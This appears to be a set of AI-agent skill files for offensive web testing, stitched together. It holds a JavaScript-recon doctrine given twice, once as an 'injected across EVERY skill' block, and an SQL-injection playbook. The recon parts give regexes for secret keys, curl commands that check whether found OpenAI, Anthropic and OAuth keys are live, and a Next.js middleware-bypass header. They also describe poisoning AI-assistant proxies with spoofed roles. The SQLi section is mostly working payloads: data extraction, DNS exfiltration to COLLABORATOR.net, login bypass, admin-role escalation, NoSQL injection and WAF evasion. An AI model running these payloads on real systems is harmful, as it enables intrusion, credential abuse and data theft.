# Next.js chunks: /_next/static/chunks/<id>.<hash>.js
# Vite chunks: /assets/<name>.<hash>.js
```

**Grep is a triage pass to prioritize — NEVER the analysis itself.** Grep finds `apikey` and
`fetch(`. It does not tell you a URL-upload feature silently proxies server-side (SSRF), or that
a role flag is set client-side and never re-checked. **Every beautified/deobfuscated file gets
read end to end, including service workers and inline scripts.** No exception — budget the time;
this step is supposed to be slow.

---

## RULE 3 — Hunt these in every file (the money list — v2 expanded)

Static-scan to triage, then READ to confirm. Scanners: `trufflehog filesystem js_files/`
(verifies live keys), `jsluice urls|secrets js_files/*.js`, `mantra -f js.txt`,
`SecretFinder -i <f> -o cli`, `LinkFinder -i beautified/ -o cli`, `xnLinkFinder`,
`nuclei -t http/exposures/ -l js.txt`, `retire.js --js`, `whispers --target js_files/`.

### Secrets / Tokens (expanded — AI era keys included)
- **AWS** `AKIA…` access key + `aws_secret` 40-char key
- **GCP** `AIza[0-9A-Za-z\-_]{35}` + service-account JSON blob (`"type":"service_account"`)
- **OpenAI** `sk-[A-Za-z0-9]{48}` and project keys `sk-proj-[A-Za-z0-9_\-]{48,}`
- **Anthropic** `sk-ant-[A-Za-z0-9\-_]{95,}` — full Claude API key
- **HuggingFace** `hf_[A-Za-z0-9]{34,}` — model download + write access
- **Replicate** `r8_[A-Za-z0-9]{40}`
- **Stripe** `sk_live_[0-9a-zA-Z]{24,}` / `sk_test_…`
- **GitHub** `ghp_[A-Za-z0-9]{36}` / `github_pat_[A-Za-z0-9_]{82}`
- **Slack** `xox[baprs]-…` / webhook `hooks.slack.com/services/…`
- **SendGrid** `SG.[A-Za-z0-9_\-]{22}.[A-Za-z0-9_\-]{43}`
- **Twilio** `AC[a-zA-Z0-9]{32}` SID + auth token
- **JWTs** `eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}`
- **Basic auth blobs** `Authorization: Basic [A-Za-z0-9+/=]{20,}`
- **OAuth** `client_id` + `client_secret` pairs
- **Firebase config** (`apiKey`, `authDomain`, `projectId` object)
- **Algolia admin key** `[A-Za-z0-9]{32}` with `adminApiKey` label
- **Mapbox** `sk.[A-Za-z0-9]{80,}`
- **Datadog** `DD_API_KEY` / `datadog-[A-Za-z0-9]{32}`
- **Intercom** `[A-Za-z0-9]{8}-[A-Za-z0-9]{4}-…` with `intercom` context
- **Shopify** `shpss_[A-Za-z0-9]{32}` / `shpat_[A-Za-z0-9]{32}`
- **Vercel** `vc_[A-Za-z0-9]{32,}` / `VERCEL_TOKEN`
- **Netlify** `netlify-[A-Za-z0-9\-_]{40}`
- **New Relic** `NRAK-[A-Za-z0-9]{27}` license key
- **PEM private keys** `-----BEGIN (RSA |EC )?PRIVATE KEY-----`

### Hidden / Internal / Staging Endpoints
Every endpoint in JS is an UNTESTED endpoint. Real payout pattern: `/api/v2/internal/users`
recovered from obfuscated JS → full user DB → $25k. Also hunt:
- **WebSocket/SSE** `ws://`, `wss://`, `/subscribe`, `/stream`, `/sse`, `/events` — WS endpoints
  skip HTTP auth middleware and are frequently unprotected
- **GraphQL subscriptions** `subscription {`, `/subscriptions`, `/graphql-ws`
- **Deprecated v1 APIs** when v2 added auth — the old version often still runs
- **`window.__NEXT_DATA__`** — Next.js SSR embeds server-side API responses verbatim in HTML;
  often contains auth tokens, session data, internal API base URLs, and user PII
- **`window.__NUXT__`** — same problem on Nuxt apps
- **`window.__remixContext`** — Remix loader data embedded in HTML

### AI / LLM conversation endpoints (usually a zero-paid-entry class)

Every vendor that ships an AI assistant on its own site has a **server-side proxy** for the
third-party model provider, and that proxy is first-party code on the vendor's origin - in scope,
and almost never audited. Find it by grepping the recovered frontend for the assistant's client
(`inkeep`, `intercom`, `crisp`, `tidio`, `zendesk`, `openai`, `anthropic`) and for the POST the
client makes; the vendor's own proxy route is usually a short `/api/<noun>` path.

Once you have it, test four things - this is where the impact hides:

1. **Is `role` validated?** A proxy that forwards the client's `role` verbatim accepts
   `role: "assistant"` and `role: "system"`. That is conversation poisoning: the model reads the
   attacker's text as its own previous output or as an instruction.
2. **Is the conversation/session id attacker-chosen?** If yes, an attacker can write into a
   conversation id they choose.
3. **Is the write authenticated at all?** A proxy that answers `200 {"status":"success"}` to an
   anonymous POST with no CSRF token and no session is an unauthenticated write primitive into a
   server-side store.
4. **Who reads it back?** This is the gate. If **nothing** reads it through any reachable path,
   you have a **write-only datastore endpoint**, which is *not* a finding on its own - record it
   as a lead with the evidence and move on. It becomes a finding the moment you find a rendering
   or consumption path (a staff dashboard, an internal tool, the assistant's own context), at
   which point it is stored-XSS or AI-context-poisoning.

**Tell the two apart before you write it up.** An endpoint that returns 200 and stores your input
is not a vulnerability by itself; the impact comes from a consumer. The same test applies to any
write-only endpoint: 10 body shapes, every read-back variant, and every sibling path - then state
plainly what you could and could not reach.


### Client-Side Auth & Roles
`isAdmin`, `role === 'admin'`, `hasPermission`, `parseJwt`, `atob(token)`,
`localStorage.setItem('admin',…)`, `featureFlags`, `canAccess`, `tier === 'enterprise'`.
Any UI/route gated ONLY client-side → call the endpoint directly with a low-priv token.

### Hidden Routes & Feature Flags
Dump SPA router table (React Router / Vue Router / Angular / Next.js pages directory).
Visit admin/beta/internal routes the nav never links. Flip feature flags (`localStorage`,
`?feature=`, cookie, JSON config, LaunchDarkly/Statsig/Split client keys) to unlock
ungated functionality.

### DOM XSS Sinks
`innerHTML`, `outerHTML`, `document.write`, `eval`, `new Function`, `setTimeout("…")`,
jQuery `$()`, `.html()`, `dangerouslySetInnerHTML`, `v-html`, Angular `bypassSecurityTrustHtml`;
sources `location.hash/search/href`, `postMessage`, `document.referrer`, `window.name` → trace source→sink.

### Prototype Pollution
`__proto__`, unsafe `merge/extend/Object.assign(x.prototype…)`, query-string parsers,
`qs.parse`/`querystring.parse` feeding into merge → gadget chain to XSS/RCE.

### Cloud & 3rd-party Refs
`*.amazonaws.com`/`s3://`, `firebaseio.com`, `storage.googleapis.com`,
`*.blob.core.windows.net`, `cloudfront.net`, `*.digitaloceanspaces.com`,
`supabase.co`, `*.neon.tech`, `*.planetscale.com` → test misconfig + takeover.

### postMessage Without Origin Check
`addEventListener('message',…)` with no `e.origin` check → cross-origin data theft / DOM XSS.

### Dependency CVEs
Map bundled lib versions to OSV/Snyk (`retire.js`). One bundled vulnerable lodash / axios /
DOMPurify / jQuery / Next.js = your bug. **2025 critical:** Next.js CVE-2025-29927
(middleware auth bypass via `x-middleware-subrequest` header — any Next.js ≤ 15.2.2).

### Historical / Version Diffing
Pull OLD JS from Wayback, diff vs live. Secrets and endpoints "removed" from current JS are
frequently STILL LIVE server-side; forgotten APIs survive in old bundles.

### Obfuscation as a Red Flag
Heavy obfuscation (`eval(function(p,a,c,k,e,d)`, string arrays, hex strings, `_0x` var names)
signals the developer was trying to hide something. Deobfuscate with `webcrack` / `synchrony` /
`de4js` and READ — the payoff rate on obfuscated code is higher than on readable code.

---

## RULE 4 — Confirm dynamically, THEN it's a finding (kill false positives)

Nothing gets reported on a regex hit alone. Prove it live:
- **OAuth client creds** → mint a real token:
  `curl -sX POST https://apigw.$T/token -H "Authorization: Basic <BLOB>" -d grant_type=client_credentials`
  → `access_token` returned = confirmed High/Crit (can't rotate without breaking prod).
- **AI API key** → call the provider's identity/model-list endpoint:
  `curl -s https://api.openai.com/v1/models -H "Authorization: Bearer $KEY"` → 200 = live.
  `curl -s https://api.anthropic.com/v1/models -H "x-api-key: $KEY" -H "anthropic-version: 2023-06-01"` → 200 = live.
- **`window.__NEXT_DATA__`** → curl the page without JS (`curl -sL https://HOST/page`) and
  parse the JSON blob from the HTML — if it contains session tokens or user PII, that's a finding.
- **"Internal" endpoint** → hit it unauth / cross-tenant and diff the response.
- **Params from JS** → fuzz `debug=true`, `admin=1`, `callback=`, `redirect=` and JS-seeded names
  (`x8` / `Arjun` from bundle var names) against the endpoints they belong to.
- **DOM XSS** → drive source→sink in real headless Chrome (Playwright preferred over Selenium);
  screenshot the alert/exfil.
- **WebSocket endpoint** → connect with `wscat`/`websocat` without auth header; send a probe message.
- **Next.js middleware bypass** → add `x-middleware-subrequest: middleware:middleware:middleware`
  header to any request behind a Next.js middleware guard; 200/data = CVE-2025-29927 confirmed.
- Feed confirmed secret keys to the **jsmax** skill for exploitation; DOM-XSS / prototype-pollution
  gadgets to the **xss-hunter-agent** skill for payload crafting.

**Only then write the report.** No "could potentially" — prove it or drop it.

---


<!-- MANDATORY-JS-RECON-DOCTRINE v1 — injected across EVERY skill. Do not delete or gate behind a condition. -->

# 🚨 MANDATORY JS RECON GATE — NO SKIP, NO EXCEPTIONS

**This block is law in every skill.** Whatever else this skill does, if a web/HTTP target is
anywhere in scope you MUST complete the JS recon pipeline below BEFORE you conclude recon,
rank surface, declare "nothing found," or move to the next phase. Skipping any step is a
**process failure, not an optimization.** There is no file-count exception, no time-pressure
exception, no "it's a small app / SPA / static site" exception.

> Client-side JS is the attack-surface map of the entire application. Every bundle, chunk,
> worker, and source map leaks endpoints, secrets, roles, feature flags, and business logic
> the server never meant you to see. Hunters who skip JS lose the P1s.

---

## RULE 1 — The three crawlers are MANDATORY on EVERY live host

Run **all three** — never just one, never "pick your favourite." Enumerate subdomains first,
then run this per host (each subdomain can ship its own bundle, secrets, and logic):

```bash
subfinder -d "$T" -all -silent | httpx -silent -mc 200 -o live_hosts.txt   # per-host, not per-apex

# PASSIVE (zero-touch history — catches dead/forgotten/rotated-but-still-live JS)
echo "$HOST" | waybackurls | grep -iE '\.js(\?|$)' | anew js.txt
echo "$HOST" | gau --subs   | grep -iE '\.js(\?|$)' | anew js.txt   # gauplus --subs = same

# ACTIVE (live DOM, dynamic <script>, chunk loads)
katana   -u "https://$HOST" -jc -jsl -d 5 -silent | grep -iE '\.js(\?|$)' | anew js.txt
hakrawler -u "https://$HOST" -d 3 -subs 2>/dev/null | grep -iE '\.js'     | anew js.txt
gospider  -s "https://$HOST" -d 3 --js 2>/dev/null  | grep -oE 'https?://\S+\.js' | anew js.txt
```

**MANUAL CRAWL is equally mandatory — tools miss auth-gated and lazy-loaded routes:**
- Open the app in a real browser with Burp/mitmproxy inline. **Log in.**
- Click through **every** route, tab, modal, multi-step wizard, settings/admin area.
- Watch the Network panel: every `.js`, every XHR/fetch, every chunk pulled on navigation
  goes into `js.txt` / the endpoint list. SPAs load chunks lazily — a route you never
  visited = a bundle you never saw = bugs you never found.
- Toggle every feature you can and note the JS that loads behind each one.
- Burp extensions **JS Miner** + **Param Miner** run passively while you browse — enable both.

---

## RULE 2 — Recover, beautify, and READ every file (never grep-only)

```bash
sort -u js.txt -o js.txt && mkdir -p js_files beautified recovered
xargs -a js.txt -P20 -I@ sh -c 'curl -sL -A "Mozilla/5.0" "@" -o "js_files/$(echo @ | md5sum | cut -c1-16).js"'
for f in js_files/*.js; do js-beautify "$f" > "beautified/$(basename "$f")"; done

# SOURCE MAPS = full original source (readable, real var names, internal paths). A 200 is game over.
while read u; do curl -so /dev/null -w "%{http_code} $u.map\n" "$u.map"; done < js.txt | grep '^200'
sourcemapper -url "https://$HOST/static/main.js.map" -output ./recovered/   # or unwebpack / webcrack

# WEBPACK: pull the runtime bootstrap's chunk-id→hash map to enumerate LAZY chunks no crawler triggered
grep -oE '[0-9]+:"[0-9a-f]{6,}"' beautified/*runtime* 2>/dev/null | head -50
```

**Grep is a triage pass to prioritize — NEVER the analysis itself.** Grep finds `apikey` and
`fetch(`. It does not tell you a URL-upload feature silently proxies server-side (SSRF), or that
a role flag is set client-side and never re-checked. **Every beautified/deobfuscated file gets
read end to end.** No exception for hundreds of files across dozens of hosts — budget the time;
this step is supposed to be slow.

---

## RULE 3 — Hunt these in every file (the money list)

Static-scan to triage, then READ to confirm. Scanners: `trufflehog filesystem js_files/` (verifies
live keys), `jsluice urls|secrets js_files/*.js`, `mantra -f js.txt`, `SecretFinder -i <f> -o cli`,
`LinkFinder -i beautified/ -o cli`, `xnLinkFinder`, `nuclei -t http/exposures/ -l js.txt`, `retire.js --js`.

- **Secrets / tokens** — AWS `AKIA…`, GCP `AIza…`, Stripe `sk_live_`, GitHub `ghp_`/`github_pat_`,
  Slack `xox…`, SendGrid `SG.`, Twilio `AC…`, JWTs `eyJ…`, `Authorization: Basic` blobs,
  `client_id`+`client_secret`, Firebase config, Algolia **admin** key, Mapbox `sk.`, private PEM keys.
- **Hidden / internal / staging endpoints** — every endpoint in JS is an UNTESTED endpoint. Grep
  `/api/`, `/internal/`, `/admin/`, `/graphql`, `v1|v2|v3`, `*-dev|staging|uat|sandbox`. Real payout
  pattern: `/api/v2/internal/users` recovered from obfuscated JS → full user DB → $25k.
- **Client-side auth & roles** — `isAdmin`, `role === 'admin'`, `hasPermission`, `parseJwt`,
  `atob(token)`, `localStorage.setItem('admin',…)`. Any UI/route gated ONLY client-side is a
  BAC/BFLA lead — call the endpoint directly with a low-priv token.
- **Hidden routes & feature flags** — dump the SPA router table (React Router / Vue Router / Angular
  route config) from the bundle → visit admin/beta/internal routes the nav never links. **Flip
  feature flags** (`localStorage`, `?feature=`, cookie, JSON config) to unlock ungated functionality.
- **Hardcoded IDs / IDOR seeds** — UUIDs and numeric `userId/orgId/accountId` belonging to other
  tenants → cross-tenant test material.
- **DOM XSS sinks** — `innerHTML`, `outerHTML`, `document.write`, `eval`, `new Function`,
  `setTimeout("…")`, jQuery `$()`, `.html()`; sources `location.hash/search/href`, `postMessage`,
  `document.referrer` → trace source→sink.
- **Prototype pollution** — `__proto__`, unsafe `merge/extend/Object.assign(x.prototype…)`,
  query-string parsers → gadget chain to XSS/RCE.
- **Cloud & 3rd-party refs** — `*.amazonaws.com`/`s3://`, `firebaseio.com`, `storage.googleapis.com`,
  `*.blob.core.windows.net`, `cloudfront.net` → test bucket/Firebase/Firestore misconfig + takeover.
- **postMessage** — `addEventListener('message',…)` with no origin check → cross-origin data theft / DOM XSS.
- **Dependency CVEs** — map bundled lib versions to OSV/Snyk (`retire.js`, `nuclei` tech-detect).
  One bundled vulnerable lodash / axios / DOMPurify / jQuery = your bug.
- **Historical / version diffing** — pull OLD JS from Wayback and **diff vs live**. Secrets and
  endpoints "removed" from current JS are frequently STILL LIVE server-side; forgotten APIs survive
  in old bundles.

---

## RULE 4 — Confirm dynamically, THEN it's a finding (kill false positives)

Nothing gets reported on a regex hit alone. Prove it live:
- **OAuth client creds** → mint a real token:
  `curl -sX POST https://apigw.$T/token -H "Authorization: Basic <BLOB>" -d grant_type=client_credentials`
  → `access_token` returned = confirmed High/Crit (can't rotate without breaking prod).
- **"Internal" endpoint** → hit it unauth / cross-tenant and diff the response.
- **Params from JS** → fuzz `debug=true`, `admin=1`, `callback=`, `redirect=` and JS-seeded names
  (`x8` / `Arjun` from bundle var names) against the endpoints they belong to.
- **DOM XSS** → drive source→sink in real headless Chrome; screenshot the alert/exfil.
- Feed confirmed secret keys to the **jsmax** skill for exploitation; DOM-XSS / prototype-pollution
  gadgets to the **xss-hunter-agent** skill for payload crafting.

**Only then write the report.** No "could potentially" — prove it or drop it.

---


# SQLi Hunter Agent — Elite SQL Injection Methodology

> **Scope reminder**: Always verify authorization before testing any live target. This skill is for authorized pentests, bug bounty programs in-scope, and CTFs only.

---

## PHASE 0 — READ BEFORE STARTING

Read the relevant reference files based on the target type:
- **Web app** → `references/web-sqli.md`
- **Android / Mobile** → `references/android-sqli.md`
- **REST / GraphQL API** → `references/api-sqli.md`
- **NoSQL (MongoDB etc.)** → `references/nosql-injection.md`
- **WAF present / payloads blocked** → `references/waf-bypass.md`
- **Payload library** → `payloads/master-payload-list.md`
- **Non-time-based SQLi (error/UNION/boolean/OOB/stacked/second-order) + NoSQL (MongoDB/Redis/CouchDB/Cassandra/DynamoDB/Firebase/Supabase) + WAF bypass (curl-based, hardened system grade)** → `~/.claude/skills/js-recon-agent/references/14-sqli-nosql-injections.md`
- **LDAP · XPath · SSTI · XXE · Command injection + Supabase/Firebase/AI-ML unauth** → `~/.claude/skills/js-recon-agent/references/15-other-injections-and-unauth.md`

Then follow the MASTER WORKFLOW below.

---

## MASTER WORKFLOW (The Kill Chain)

### STEP 1 — RECON & SURFACE MAPPING

**Goal**: Find every injectable parameter — don't assume, enumerate.

**Attack Surface Checklist**:
```
GET/POST parameters          → id=, search=, q=, filter=, sort=, page=
URL path segments            → /user/123, /product/electronics
HTTP Headers                 → X-Forwarded-For, User-Agent, Referer, Cookie, X-Custom-*
JSON body keys               → {"username":"...", "filter":{...}}
XML body                     → <id>...</id>
GraphQL variables            → query { user(id: "...") }
Multipart form fields        → file upload metadata, filename=
Order/sort parameters        → orderBy=name, sortDir=asc
Search/filter fields         → especially ORM-built queries
Pagination params            → limit=, offset=, page=
Authentication params        → username, password, token, remember_me
Registration/profile fields  → username, email, address (→ 2nd order!)
Password reset tokens
Android: SharedPreferences, SQLite queries, ContentProvider URIs
API: route parameters, query strings, request body, auth headers
```

**Token-efficient recon tools** (use in this order, stop when surface found):
```bash
# Fast URL + param discovery
gau --subs TARGET | grep -E '\?.*=' | uro | tee params.txt
waybackurls TARGET | grep '=' | uro >> params.txt
katana -u https://TARGET -d 5 -jc -ef png,jpg,css -o katana.txt

# Extract parameters
cat params.txt | grep -oP '[?&][^=&]+(?==)' | sort -u

# JS endpoint mining (feeds into 2nd order discovery)
cat katana.txt | grep '\.js$' | jsluice urls | grep -E '\?.*='

# For Android: extract SQLite query strings from APK
jadx -d output/ target.apk && grep -r "rawQuery\|execSQL\|query(" output/ --include="*.java"
```

---

### STEP 2 — FINGERPRINT FIRST (Smart, Not Hard)

**Rule**: Never fire a full payload set blind. Fingerprint the DBMS first with minimal probes.

**Probe sequence** (use Burp Repeater / curl):

```
Step 1 — Break the query (detect injection point type):
  '              → string context
  "              → alternate string delimiter  
  `              → MySQL backtick context
  )              → close parenthesis context
  ')             → string + paren
  1' AND '1'='1  → string boolean
  1 AND 1=1      → numeric boolean
  1;--           → stacked query attempt

Step 2 — Confirm with benign boolean:
  1 AND 1=1--    → should behave NORMALLY
  1 AND 1=2--    → should behave DIFFERENTLY (no data / error)
  If both same → blind/filtered; escalate to time-based

Step 3 — DBMS fingerprint via error messages OR timing:
  MySQL:      ' AND extractvalue(1,concat(0x7e,version()))--
  MSSQL:      ' AND 1=CONVERT(int,@@version)--
  PostgreSQL: ' AND 1=cast(version() as int)--
  Oracle:     ' AND 1=utl_inaddr.get_host_address(version)--
  SQLite:     ' AND 1=CAST(sqlite_version() AS INT)--

Step 4 — If no visible error, try time-based DBMS probe:
  MySQL:      ' AND SLEEP(3)--
  MSSQL:      '; WAITFOR DELAY '0:0:3'--
  PostgreSQL: ' AND pg_sleep(3)--
  Oracle:     ' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)--
  SQLite:     (no native sleep; use heavy query instead)
```

**STOP**: After fingerprint, you know:
- Injection point location (param / header / body key)
- Context (string / numeric / blind / error-visible)
- DBMS type

Now proceed to the matching exploitation path.

---

### STEP 3 — EXPLOIT (By Type)

#### 3A — ERROR-BASED (fastest data extraction when visible)

**MySQL** (extractvalue / updatexml):
```sql
' AND extractvalue(1,concat(0x7e,(SELECT database()),0x7e))--
' AND updatexml(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()),0x7e),1)--
' AND updatexml(1,concat(0x7e,(SELECT group_concat(column_name) FROM information_schema.columns WHERE table_name='users'),0x7e),1)--
```

**MSSQL** (CONVERT trick):
```sql
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
' AND 1=CONVERT(int,(SELECT TOP 1 column_name FROM information_schema.columns WHERE table_name='users'))--
' AND 1=CONVERT(int,(SELECT TOP 1 CAST(username+':'+password AS NVARCHAR) FROM users))--
```

**PostgreSQL** (CAST):
```sql
' AND CAST((SELECT version()) AS INT)=1--
' AND CAST((SELECT table_name FROM information_schema.tables LIMIT 1) AS INT)=1--
' AND 1=(SELECT 1 FROM(SELECT count(*),concat((SELECT database()),floor(rand(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**Oracle** (XMLType / UTL):
```sql
' AND 1=2 UNION SELECT XMLType('<x>'||(SELECT banner FROM v$version WHERE rownum=1)||'</x>') FROM dual--
' AND 1=UTL_INADDR.get_host_address((SELECT banner FROM v$version WHERE rownum=1))--
```

#### 3B — UNION-BASED (when output is reflected)

```sql
-- Step 1: Find column count
ORDER BY 1--   (increment until error → N-1 is column count)
UNION SELECT NULL--
UNION SELECT NULL,NULL--   (repeat until no error)

-- Step 2: Find printable column
UNION SELECT NULL,'SQLI_TEST',NULL--   (look for string in response)

-- Step 3: Extract data
UNION SELECT NULL,database(),NULL--
UNION SELECT NULL,group_concat(table_name),NULL FROM information_schema.tables WHERE table_schema=database()--
UNION SELECT NULL,group_concat(column_name),NULL FROM information_schema.columns WHERE table_name='users'--
UNION SELECT NULL,concat(username,0x3a,password),NULL FROM users LIMIT 1--
```

#### 3C — BLIND BOOLEAN-BASED (no visible output, no errors)

Use binary search pattern to extract data character by character:

```sql
-- Confirm blind:
1 AND 1=1--  (normal)   vs   1 AND 1=2--  (different)

-- Extract DB name length:
1 AND (SELECT LENGTH(database()))>5--

-- Extract DB name char by char (binary search):
1 AND ASCII(SUBSTRING((SELECT database()),1,1))>64--
1 AND ASCII(SUBSTRING((SELECT database()),1,1))>77--
1 AND ASCII(SUBSTRING((SELECT database()),1,1))=109--  → 'm'

-- Complex boolean payload (nav1n0x style):
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

**Automate blind extraction** with sqlmap AFTER manual confirmation:
```bash
sqlmap -u "URL?id=1*" --level=5 --risk=3 --technique=B --dbms=mysql --batch --dbs
```

#### 3D — TIME-BASED BLIND (most stealthy, async-safe)

**Critical insight**: If an app processes params asynchronously (background threads, analytics logging), time-based may **fail silently** even on vulnerable params. Always try OOB next.

```sql
-- MySQL (confirm with 3s delay):
1' AND IF(ORD(MID((SELECT IFNULL(CAST(DATABASE() AS NCHAR),0x20)),1,1))>77,SLEEP(3),0)--

-- MSSQL:
'; IF (SELECT COUNT(*) FROM sysobjects WHERE xtype='U')>0 WAITFOR DELAY '0:0:3'--

-- PostgreSQL:
'; SELECT CASE WHEN (LENGTH(current_database())>1) THEN pg_sleep(3) ELSE pg_sleep(0) END--

-- Oracle:
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65)||CHR(65)||CHR(65),3)--

-- Complex nav1n0x time-based:
' AND IF(ORD(MID((SELECT IFNULL(CAST(DATABASE() AS NCHAR),0x20)),1,1))>77,SLEEP(5),0)--
```

#### 3E — OUT-OF-BAND / OAST (async targets, $20k-earning technique)

> Use when time-based fails but param is likely vulnerable. Detects async SQLi, second-order, and logging injections. Use Burp Collaborator or interactsh.

```sql
-- MySQL (DNS):
LOAD_FILE(concat('\\\\',database(),'.COLLABORATOR.net\\a'))
' UNION SELECT LOAD_FILE(concat(0x5c5c5c5c,(SELECT database()),0x2e,0x434f4c4c41424f5241544f52,0x2eNET,0x5c61))--

-- MSSQL (DNS via xp_dirtree):
'; exec master..xp_dirtree '//'+@@version+'.COLLABORATOR.net/a'--

-- PostgreSQL (DNS via COPY):
'; COPY (SELECT '') TO PROGRAM 'nslookup '||(SELECT current_database())||'.COLLABORATOR.net'--

-- Oracle (DNS via UTL_HTTP):
' UNION SELECT UTL_HTTP.REQUEST('http://COLLABORATOR.net/'||(SELECT banner FROM v$version WHERE rownum=1)) FROM dual--
```

**Strategy**: Unique subdomain per parameter tested → precise source tracking in Collaborator logs.

---

### STEP 4 — SECOND-ORDER SQLi (most missed, highest signal-to-noise)

**Attack vectors** (store malicious input, trigger later):
```
Registration → username, display name, bio
Profile update → address, company, email
Referral/invite codes
Password change → old password field
File upload → filename metadata
API: PUT /users/{id} with payload in body fields
```

**Payloads to store**:
```sql
admin'--
' OR 1=1--
attacker'; UPDATE users SET role='admin' WHERE username='attacker'--
test' UNION SELECT NULL,password,NULL FROM users--
```

**Trigger flow**:
1. Store payload in registration/profile
2. Perform action that retrieves and uses that field in a new SQL query (password reset, admin panel lookup, search by stored value)
3. Observe delayed error/behavior change

**Source code signals** (white-box):
```python
# Dangerous patterns (stored value used raw in query):
cursor.execute(f"SELECT * FROM users WHERE username = '{stored_value}'")
db.query("SELECT * FROM orders WHERE customer = '" + username_from_db + "'")
```

---

### STEP 5 — AUTH BYPASS

```sql
-- Classic:
admin'--
admin'/*
' OR 1=1--
' OR '1'='1
' OR 1=1#
') OR ('1'='1
' OR 'x'='x

-- Username field specific:
admin'--
admin'#
') OR 1=1--
' OR 1=1 LIMIT 1--

-- Login form (both fields controlled):
username: admin'--  password: anything
username: ' OR 1=1-- password: anything

-- Hash bypass (MSSQL):
' AND 1=CONVERT(int,(SELECT password FROM users WHERE username='admin'))--
```

---

### STEP 6 — NoSQL INJECTION (MongoDB focus)

```javascript
// Auth bypass via operator injection (JSON body):
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$regex": "^admin"}, "password": {"$ne": ""}}

// $where JavaScript injection (when enabled):
{"$where": "sleep(5000); return true;"}
{"$where": "function(){ return this.username == 'admin'; }"}

// Blind NoSQL extraction via regex:
{"username": {"$regex": "^a"}, "password": {"$exists": true}}
{"username": {"$regex": "^ad"}, "password": {"$exists": true}}
// (iterate regex prefix to extract character-by-character)

// URL-encoded (GET params):
?username[$ne]=x&password[$ne]=x
?username[$regex]=^admin&password[$ne]=x
?filter[$where]=sleep(5000)

// Array injection:
{"username": {"$in": ["admin","administrator","root"]}, "password": {"$ne": null}}
```

**Timing attack on MongoDB**:
```javascript
{"username": "admin", "password": {"$regex": "^a.*", "$options": "i"}}
// If response delays → character matches → build password character-by-character
```

---

### STEP 7 — API & GRAPHQL SQLi

**REST API injection surfaces**:
```
GET /api/users?id=1 UNION SELECT...
GET /api/search?q=test' OR 1=1--
POST /api/login  body: {"user":"admin'--","pass":"x"}
GET /api/products?sort=name; DROP TABLE--
GET /api/v2/items/1' OR '1'='1
X-User-ID: 1 UNION SELECT...
```

**GraphQL injection**:
```graphql
# Inject in argument values:
{ user(id: "1 UNION SELECT username,password FROM users--") { name } }
{ search(query: "test' OR 1=1--") { results } }

# Introspection first to map schema:
{ __schema { types { name fields { name } } } }
```

**Android ContentProvider injection**:
```java
// Vulnerable pattern:
Cursor c = db.rawQuery("SELECT * FROM data WHERE id=" + uri.getLastPathSegment(), null);

// Test via ADB:
adb shell content query --uri content://com.target.app.provider/users/1%20OR%201=1
adb shell content query --uri "content://com.target.app/items/1' UNION SELECT name,sql,null FROM sqlite_master--"
```

---

### STEP 8 — WAF BYPASS (when payloads are blocked)

**Bypass decision tree** (try in order, stop when one works):

```
1. CASE MIXING:        uNioN SeLecT
2. INLINE COMMENTS:    UN/**/ION/**/SEL/**/ECT
3. URL ENCODING:       %27 (') %20 (space) %23 (#)
4. DOUBLE ENCODING:    %2527 (%27 double-encoded)
5. WHITESPACE SUBS:    UNION%0ASELECT / UNION%09SELECT / UNION%0DSELECT
6. HEX ENCODING:       0x61646D696E (hex for 'admin')
7. CHAR FUNCTION:      CHAR(65)||CHAR(100)||CHAR(109)
8. STRING CONCAT:      'ad'||'min' / 'ad'+'min' / concat('ad','min')
9. SCIENTIFIC:         1e0 instead of 1
10. NEGATIVE INDEX:    /*!50000UNION*//*!50000SELECT*/
11. HPP (param):       ?id=1&id=UNION+SELECT--
12. CHUNKED ENCODING:  Transfer-Encoding: chunked (split payload across chunks)
13. JSON UNICODE:      {"user": "\u0061dmin'--"}
14. BASE64 (MySQL):    FROM_BASE64('c2VsZWN0IHZlcnNpb24oKQ==')
```

**WAF-specific cheat payloads**:
```sql
-- Cloudflare bypass:
' /*!UNION*/ /*!SELECT*/ NULL,NULL--
%27+UNION+SELECT+NULL,NULL--

-- ModSecurity bypass:
'/*! UNION *//*! SELECT */NULL--

-- Akamai bypass:
1+UNION+SELECT+0x61646d696e,0x70617373--

-- Generic comment combo:
' UNION/**/SELECT/**/NULL,/**/NULL/**/--

-- Newline in keyword:
UNION
SELECT NULL--
```

---

### STEP 9 — FALSE POSITIVE ELIMINATION

**Critical checks before reporting**:

| Observation | False Positive Check |
|-------------|---------------------|
| Sleep delay occurred | Re-test 3x — is delay consistent? Network jitter? |
| Error message appeared | Is error from app logic (not DB)? Check non-SQL input |
| Boolean diff in response | Is diff meaningful (data change) or cosmetic (whitespace)? |
| OOB callback received | Is SSRF also possible without SQLi? |
| UNION output returned | Is it reflected from input or actual DB data? |

**Confirming TRUE POSITIVE**:
```
1. Boolean proof: both AND 1=1 (normal) AND AND 1=2 (different) must hold
2. Time proof: delay must be consistent and proportional (SLEEP(3) ≈ 3s, SLEEP(6) ≈ 6s)
3. Data proof: extract benign DB value (version(), database()) — never exfiltrate real PII
4. WAF false error: inject benign string that looks like SQL → no error? Then the error is from DB
```

---

### STEP 10 — CHAINING SQLi WITH OTHER BUGS

**High-value SQLi chains**:
```
SQLi → Auth Bypass → Admin Panel Access → RCE
SQLi → User Enumeration → Password Hash Dump → Account Takeover
SQLi (LOAD_FILE) → LFI/File Read
SQLi (INTO OUTFILE) → RCE / Webshell write
SQLi → SSRF via OOB DNS/HTTP callbacks
SQLi → Privilege Escalation (UPDATE role/is_admin)
SQLi + IDOR → Horizontal Privilege Escalation
SQLi + CSRF → Stored Auth Bypass
Second-Order SQLi → Blind XSS equivalent pattern (store → trigger admin action)
NoSQL Injection → Authentication Bypass → JWT Manipulation
```

---

### STEP 11 — PoC & REPORTING

**Minimum PoC requirements**:
```
1. Exact HTTP request (redacted sensitive data)
2. Payload used (URL-decoded)
